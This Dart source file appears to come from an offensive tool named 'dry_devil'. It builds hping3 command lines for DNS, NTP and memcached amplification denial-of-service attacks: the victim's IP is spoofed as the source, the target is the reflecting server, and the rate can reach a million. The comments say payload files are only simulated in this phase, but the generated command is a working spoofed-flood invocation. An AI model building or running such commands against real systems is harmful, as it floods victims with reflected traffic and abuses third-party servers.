import 'package:dry_devil/core/result/result.dart';
import 'package:dry_devil/modules/dos/entities/dos_run_config.dart';
import 'package:dry_devil/modules/dos/services/command_builder/dos_argv_support.dart';
import 'package:dry_devil/modules/dos/services/command_builder/i_dos_argv_builder.dart';

/// Builds amplification/reflection invocations.
///
/// The target is the resolver/amplifier and `spoofSource` is the victim. The
/// payload is selected from an allowlist and mapped to a simulated `-E` file;
/// this phase does not create or ship payload files.
final class AmplificationArgvBuilder implements IDosArgvBuilder {
  const AmplificationArgvBuilder();

  static const payloadValues = <String>[
    'dns_any',
    'ntp_monlist',
    'memcached_stats',
  ];

  /// Simulated directory used until the supervisor materializes real payloads.
  static const simulatedPayloadDirectory = 'dry-devil-payloads';

  @override
  Result<List<String>> build(DosRunConfig config) {
    final defaultPort = switch (config.techniqueId) {
      'dns_amplification' => 53,
      'ntp_amplification' => 123,
      'memcached_amplification' => 11211,
      _ => null,
    };
    if (defaultPort == null) return DosArgvSupport.invalid('technique');

    final target = DosArgvSupport.asString(config.target);
    if (target == null || !DosArgvSupport.isHost(target)) {
      return DosArgvSupport.invalid('target');
    }

    final spoofSource = DosArgvSupport.stringParam(config, 'spoofSource');
    if (spoofSource == null || !DosArgvSupport.isIpv4(spoofSource)) {
      return DosArgvSupport.invalid('spoof_source');
    }

    final payload = DosArgvSupport.stringParam(config, 'payload');
    if (payload == null || !payloadValues.contains(payload)) {
      return DosArgvSupport.invalid('payload');
    }

    final port = DosArgvSupport.intParam(config, 'port', fallback: defaultPort);
    if (!DosArgvSupport.isPort(port)) {
      return DosArgvSupport.invalid('port');
    }

    final rawRate = config.param('rate');
    final rate = DosArgvSupport.intParam(config, 'rate');
    if (rawRate != null && rate == null) {
      return DosArgvSupport.invalid('rate');
    }
    if (rate != null && !DosArgvSupport.inRange(rate, min: 1, max: 1000000)) {
      return DosArgvSupport.invalid('rate');
    }

    final argv = <String>[
      'hping3',
      '--udp',
      '-a',
      spoofSource,
      '-p',
      '$port',
      '-E',
      '$simulatedPayloadDirectory/$payload.bin',
    ];
    argv.addAll(DosArgvSupport.hpingRateArgs(rate));
    argv.add(target);
    return Success<List<String>>(argv);
  }
}
